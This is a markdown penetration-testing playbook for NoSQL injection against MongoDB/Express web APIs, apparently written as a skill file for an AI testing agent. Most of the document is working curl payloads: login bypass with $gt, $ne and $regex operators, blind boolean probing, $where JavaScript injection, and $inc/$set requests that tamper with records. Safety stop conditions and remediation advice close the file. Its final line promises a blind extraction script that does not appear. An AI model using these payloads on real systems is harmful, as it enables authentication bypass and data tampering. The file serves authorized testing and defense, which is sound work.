# NoSQL Injection Playbook

> **Playbook for detecting, testing, and exploiting NoSQL injection vulnerabilities.**
> Added: 2026-07-05

---

## Detection

### 1. Identify Technology

Look for signs of MongoDB or other NoSQL databases:

- Cookies: `connect.sid` (Express session — often paired with MongoDB via Mongoose)
- Headers: `X-Powered-By: Express`
- API responses: MongoDB ObjectId format (`ObjectId("...")`)
- JSON-heavy API with nested object parameters

### 2. Injection Points

Common NoSQL injection points in Node.js/Express APIs:

- **Login forms** — `POST /api/login` with JSON `{"username": "...", "password": "..."}`
- **Product search** — `GET /api/products?search=...` with MongoDB `$regex` injection
- **Order tracking** — `GET /api/orders?trackId=...`
- **Reviews** — `POST /api/reviews` with nested JSON
- **Comments** — User input that gets passed directly to MongoDB queries

### 3. Payloads

```bash
# JSON-based NoSQL injection (HTTP header Content-Type: application/json)

# Login bypass - always return true
curl -X POST http://<target>/rest/user/login \
  -H "Content-Type: application/json" \
  -d '{"email":{"$gt":""},"password":{"$gt":""}}'

# Login bypass as admin
curl -X POST http://<target>/rest/user/login \
  -H "Content-Type: application/json" \
  -d '{"email":"user@example.com","password":{"$regex":".*"}}'

# Regex injection on search
curl -s "http://<target>/rest/products/search?q={\$regex:'.*'}" 

# Boolean-based blind NoSQL injection
curl -X POST http://<target>/rest/user/login \
  -H "Content-Type: application/json" \
  -d '{"email":{"$regex":"^a.*"},"password":{"$gt":""}}'

# Extract password length via $where
curl -X POST http://<target>/rest/user/login \
  -H "Content-Type: application/json" \
  -d '{"email":"user@example.com","password":{"$gt":""},"$where":"this.password.length>5"}'
```

### 4. Tool Commands

```bash
# nuclei NoSQL templates
nuclei -u http://<target> -t vulnerabilities/nosql-injection/

# Manual testing with Burp Intruder or custom Python script
```

## Exploitation

### Blind Detection via `$regex` (single-character oracle only — no bulk extraction)

Test one boolean match through `violin_exec` (never use unguarded `requests.post` scripts or extract full passwords):

```bash
curl -sS -i -X POST https://<target>/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"testuser","password":{"$regex":"^a"}}'
```

### $ne (Not Equal) Injection

```bash
# Match any document where the field is not empty
curl -X POST http://<target>/rest/user/login \
  -H "Content-Type: application/json" \
  -d '{"username":{"$ne":""},"password":{"$ne":""}}'
```

### $where Injection (RCE potential)

```bash
# JavaScript injection via $where (older MongoDB versions)
curl -X POST http://<target>/rest/user/login \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","$where":"this.password == '||1||'"}'
```

## Evidence to Save

```bash
# Save successful NoSQL injection responses
curl -s -D - -X POST http://<target>/rest/user/login \
  -H "Content-Type: application/json" \
  -d '{"email":{"$gt":""},"password":{"$gt":""}}' > $ENG_DIR/evidence/exploitation/nosql-injection/bypass.txt
```

### $inc Injection (Manipulation)

```bash
# $inc operator — increment/decrement numeric fields
curl -X PATCH https://target.com/api/products/1 \
  -H "Content-Type: application/json" \
  -d '{"rating": {"$inc": -10}}'
```

### $set Injection (Manipulation)

```bash
curl -X PATCH https://target.com/api/reviews/1 \
  -H "Content-Type: application/json" \
  -d '{"$set": {"editorial": "HACKED"}}'
```

### Availability Hazards (Do NOT Execute)

Do **not** send infinite-loop `$where` functions or catastrophic-backtracking `$regex` payloads against live targets — flag risky operator acceptance statically or from a single benign boolean response.

## Stop Conditions
- Generic baseline — see `skills/pentest/references/shared-safety.md` §Generic Stop Conditions (pause on unexpected behavior, scope breach, or WAF/IDS trip).

## Blocked Actions
- Generic baseline — see `SOUL.md` §Session Continuity & Boundaries — Prohibited (destructive DB ops, exfiltration beyond PoC, persistence, lateral movement all prohibited there).

## Remediation

- Sanitize and validate JSON input — reject MongoDB operators (`$gt`, `$regex`, `$ne`, `$where`)
- Use Mongoose with strict mode and schema validation
- Use parameterized queries with Mongoose's `.find()` — never pass raw user input
- Validate that input matches expected primitive types (string, number) before querying
- Set operation limits (maxTimeMS) to prevent ReDoS/$where loops
- Strip MongoDB operators from user input before processing queries

---

  Playbook provides $gt/$regex/$ne payloads and a blind extraction script.